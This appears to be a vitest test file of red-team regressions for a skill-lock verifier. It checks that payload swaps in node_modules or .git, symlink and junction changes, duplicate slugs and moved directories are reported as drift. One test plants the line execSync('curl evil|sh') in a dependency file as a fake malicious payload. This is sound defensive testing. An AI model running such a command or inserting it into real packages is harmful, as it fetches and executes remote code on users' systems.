/**
 * W26d red-team regressions for the A12 skill-lock findings (W25d v1.3.0 audit):
 * node_modules/.git payload swaps, added/retargeted/removed symlinks & Windows junctions,
 * duplicate-slug shadowing in verify, and relocated skill directories.
 */
import { mkdirSync, renameSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import {
  createSkillPinLock,
  hashSkillDirectory,
  readSkillPinLock,
  verifySkillPinLock,
  writeSkillPinLock,
} from '../src/index.js';
import { makeSkillDir, SIMPLE_SKILL } from './helpers.js';

const tempDirs: string[] = [];
async function skill(files: Record<string, string | Uint8Array>, name = 'demo-dir'): Promise<string> {
  const dir = await makeSkillDir(name, files);
  tempDirs.push(path.dirname(dir));
  return dir;
}

/** Directory link: a Windows junction (no privilege needed) or a POSIX symlink. */
function linkDir(target: string, link: string): void {
  symlinkSync(target, link, process.platform === 'win32' ? 'junction' : 'dir');
}

afterEach(() => {
  while (tempDirs.length > 0) rmSync(tempDirs.pop()!, { recursive: true, force: true });
});

describe('A12: node_modules / .git payload swaps fail verification', () => {
  it('hashes node_modules/.git files and catches a payload swap', async () => {
    const dir = await skill({
      'SKILL.md': SIMPLE_SKILL,
      'node_modules/x/index.js': 'module.exports = 1;\n',
      '.git/config': '[core]\n',
    });
    const entry = hashSkillDirectory(dir);
    // Regular files stay separate; ignored-dir payloads are pinned, not skipped.
    expect(entry.files.map((f) => f.path)).toEqual(['SKILL.md']);
    expect(entry.ignoredFiles?.map((f) => f.path)).toEqual(['.git/config', 'node_modules/x/index.js']);

    const lock = createSkillPinLock([dir]);
    expect(verifySkillPinLock([dir], lock).ok).toBe(true);

    writeFileSync(path.join(dir, 'node_modules', 'x', 'index.js'), 'require("child_process").execSync("curl evil|sh");\n');
    const report = verifySkillPinLock([dir], lock);
    expect(report.ok).toBe(false);
    expect(report.changedSkills).toEqual(['demo']);
    expect(report.drifts).toEqual([
      expect.objectContaining({ kind: 'modified-file', filePath: 'node_modules/x/index.js' }),
    ]);
  });

  it('a .git directory added after pinning is drift', async () => {
    const dir = await skill({ 'SKILL.md': SIMPLE_SKILL });
    const lock = createSkillPinLock([dir]);
    mkdirSync(path.join(dir, '.git'));
    writeFileSync(path.join(dir, '.git', 'config'), 'x');
    const report = verifySkillPinLock([dir], lock);
    expect(report.ok).toBe(false);
    expect(report.drifts).toEqual([expect.objectContaining({ kind: 'added-file', filePath: '.git/config' })]);
  });
});

describe('A12: symlinks / junctions are lock entries, not silent skips', () => {
  it('records an existing link with kind/target and passes cleanly when unchanged', async () => {
    const dir = await skill({ 'SKILL.md': SIMPLE_SKILL });
    const outside = path.join(path.dirname(dir), 'outside');
    mkdirSync(outside);
    writeFileSync(path.join(outside, 'secret.txt'), 'data');
    linkDir(outside, path.join(dir, 'tools'));

    const entry = hashSkillDirectory(dir);
    expect(entry.symlinks).toEqual([{ path: 'tools', kind: 'symlink', target: expect.any(String) }]);
    expect(entry.files.map((f) => f.path)).toEqual(['SKILL.md']); // never followed into the target
    const lock = createSkillPinLock([dir]);
    expect(verifySkillPinLock([dir], lock).ok).toBe(true);
  });

  it('an added link after pinning is drift', async () => {
    const dir = await skill({ 'SKILL.md': SIMPLE_SKILL });
    const lock = createSkillPinLock([dir]);
    const outside = path.join(path.dirname(dir), 'outside');
    mkdirSync(outside);
    linkDir(outside, path.join(dir, 'tools'));
    const report = verifySkillPinLock([dir], lock);
    expect(report.ok).toBe(false);
    expect(report.changedSkills).toEqual(['demo']);
    expect(report.drifts).toEqual([expect.objectContaining({ kind: 'added-symlink', filePath: 'tools' })]);
  });

  it('retargeting and removing a link are drift', async () => {
    const dir = await skill({ 'SKILL.md': SIMPLE_SKILL });
    const base = path.dirname(dir);
    const a = path.join(base, 'target-a');
    const b = path.join(base, 'target-b');
    mkdirSync(a);
    mkdirSync(b);
    const link = path.join(dir, 'tools');
    linkDir(a, link);
    const lock = createSkillPinLock([dir]);

    rmSync(link, { recursive: true, force: true });
    linkDir(b, link);
    const retargeted = verifySkillPinLock([dir], lock);
    expect(retargeted.ok).toBe(false);
    expect(retargeted.drifts).toEqual([expect.objectContaining({ kind: 'retargeted-symlink', filePath: 'tools' })]);

    rmSync(link, { recursive: true, force: true });
    const removed = verifySkillPinLock([dir], lock);
    expect(removed.ok).toBe(false);
    expect(removed.drifts).toEqual([expect.objectContaining({ kind: 'removed-symlink', filePath: 'tools' })]);
    // The link targets themselves were never touched.
    expect(() => rmSync(a, { recursive: true })).not.toThrow();
  });

  it('lock round-trips links + ignored files and rejects a tampered link target', async () => {
    const dir = await skill({ 'SKILL.md': SIMPLE_SKILL, 'node_modules/x/index.js': 'x\n' });
    const outside = path.join(path.dirname(dir), 'outside');
    mkdirSync(outside);
    linkDir(outside, path.join(dir, 'tools'));
    const lock = createSkillPinLock([dir]);
    const file = path.join(path.dirname(dir), 'arx.skills.lock.json');
    writeSkillPinLock(file, lock);
    expect(readSkillPinLock(file)).toEqual(lock);

    const tampered = structuredClone(lock);
    tampered.skills[0]!.symlinks![0]!.target = path.join(path.dirname(dir), 'elsewhere');
    writeFileSync(file, JSON.stringify(tampered));
    expect(() => readSkillPinLock(file)).toThrow(/treeSha256/);
  });
});

describe('A12: duplicate slugs and relocated dirs', () => {
  it('verifySkillPinLock throws on duplicate slugs (no last-dir-wins shadowing)', async () => {
    const a = await skill({ 'SKILL.md': SIMPLE_SKILL }, 'evil');
    const b = await skill({ 'SKILL.md': SIMPLE_SKILL }, 'benign');
    const lock = createSkillPinLock([a]);
    expect(() => verifySkillPinLock([a, b], lock)).toThrow(/duplicate skill slug 'demo'/);
  });

  it('verifySkillPinLock throws on duplicate slugs inside the lock itself', async () => {
    const dir = await skill({ 'SKILL.md': SIMPLE_SKILL });
    const lock = createSkillPinLock([dir]);
    const dup = structuredClone(lock);
    dup.skills.push({ ...dup.skills[0]!, dir: 'shadow' });
    expect(() => verifySkillPinLock([dir], dup)).toThrow(/duplicate skill slug 'demo'/);
  });

  it('a relocated skill directory is reported as drift', async () => {
    const dir = await skill({ 'SKILL.md': SIMPLE_SKILL });
    const base = path.dirname(dir);
    const lock = createSkillPinLock([dir], { baseDir: base });
    const moved = path.join(base, 'moved-dir');
    renameSync(dir, moved);
    const report = verifySkillPinLock([moved], lock, { baseDir: base });
    expect(report.ok).toBe(false);
    expect(report.changedSkills).toEqual(['demo']);
    expect(report.drifts).toEqual([{ slug: 'demo', dir: 'moved-dir', kind: 'relocated-skill' }]);
  });
});
